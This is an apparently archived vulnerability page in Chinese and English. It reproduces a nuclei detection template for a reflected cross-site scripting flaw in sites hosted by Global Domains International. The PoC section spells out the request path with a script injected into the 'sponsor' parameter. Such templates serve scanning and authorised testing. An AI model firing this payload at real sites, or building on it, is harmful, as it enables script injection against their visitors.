---
title: 'global-domains-xss: Global Domains International - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: global domains xss
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/global-domains-xss.yaml
biupoc_url: https://poc.biu.life/ti/ERIi0DlJgbsU5aFn2GKqDPHHnyUnx09xENnAq6SczRkvTF6ycm5CroncI4H8wP29A32Aww74kRZorjPwYtID-RnDKiy3G85afZqJ6bABdesDFu3x4G0
references:
- https://s4e.io/tools/global-domains-international-cross-site-scripting
- https://www.facebook.com/globaldomainsinternational/posts/tips-for-better-website-security-httpsbitly4gh2gqs/1086608800182245/
- https://www.facebook.com/globaldomainsinternational/posts/important-domain-name-security-measures-to-know-httpsbitly2xsulkr/1248447013998422/
- https://github.com/Exploit-install/ExploitOnCLI/blob/master/update/exploit4arab.txt
---

# global-domains-xss: Global Domains International - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ERIi0DlJgbsU5aFn2GKqDPHHnyUnx09xENnAq6SczRkvTF6ycm5CroncI4H8wP29A32Aww74kRZorjPwYtID-RnDKiy3G85afZqJ6bABdesDFu3x4G0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：global domains xss
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sites hosted by Global Domains International, Inc. have cross-site scripting and directory traversal vulnerabilities.

## PoC

```yaml
id: global-domains-xss

info:
  name: Global Domains International - Cross-Site Scripting
  author: princechaddha
  severity: high
  description: |
    Sites hosted by Global Domains International, Inc. have cross-site scripting and directory traversal vulnerabilities.
  reference:
    - https://cxsecurity.com/issue/WLB-2018020247
    - https://packetstormsecurity.com/files/126545/Global-Domains-International-Cross-Site-Scripting-Traversal.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 1
  tags: globaldomains,xss,packetstorm,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.dhtml?sponsor=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "</script><script>alert(document.domain)</script>"

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022054f2f0e350b8dcd33dc19af4022f3cf64b695e59397893c3eacf0b9ffb025a1c022100a8113db09b8768fe03226bcba7aa90215abc715a6fc8ee3f74ffb8738a778f10:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_global-domains-xss-global-domains-international-cross-site-scripting.yaml`](../../pocs/2025/2025_global-domains-xss-global-domains-international-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/global-domains-xss.yaml
- https://s4e.io/tools/global-domains-international-cross-site-scripting
- https://www.facebook.com/globaldomainsinternational/posts/tips-for-better-website-security-httpsbitly4gh2gqs/1086608800182245/
- https://www.facebook.com/globaldomainsinternational/posts/important-domain-name-security-measures-to-know-httpsbitly2xsulkr/1248447013998422/
- https://github.com/Exploit-install/ExploitOnCLI/blob/master/update/exploit4arab.txt
